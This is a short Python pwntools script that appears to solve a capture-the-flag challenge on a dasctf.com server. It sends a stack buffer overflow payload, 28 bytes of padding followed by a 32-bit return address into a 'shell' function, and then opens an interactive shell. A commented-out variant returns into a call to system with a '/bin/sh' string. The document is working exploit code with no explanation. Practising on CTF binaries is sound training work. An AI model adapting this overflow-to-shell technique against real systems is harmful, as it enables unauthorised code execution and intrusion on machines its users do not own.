from pwn import *
context(log_level = 'debug')

q = remote("af366370c78f477e1b7b850e.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="af366370c78f477e1b7b850e.tcp-ctf2.dasctf.com")
# shell	.text	0804851B	00000019	0000000C		R	.	.	.	.	.	B	.	.	.
payload = b'a' * (0x18 + 0x4) + p32(0x804851B)

# .text:08048529                 call    _system
# .rodata:08048650	00000008	C	/bin/sh
# payload = b'a' * (0x18 + 0x4) + p32(0x08048529) + p32(0x08048650)
q.sendline(payload)
q.interactive()
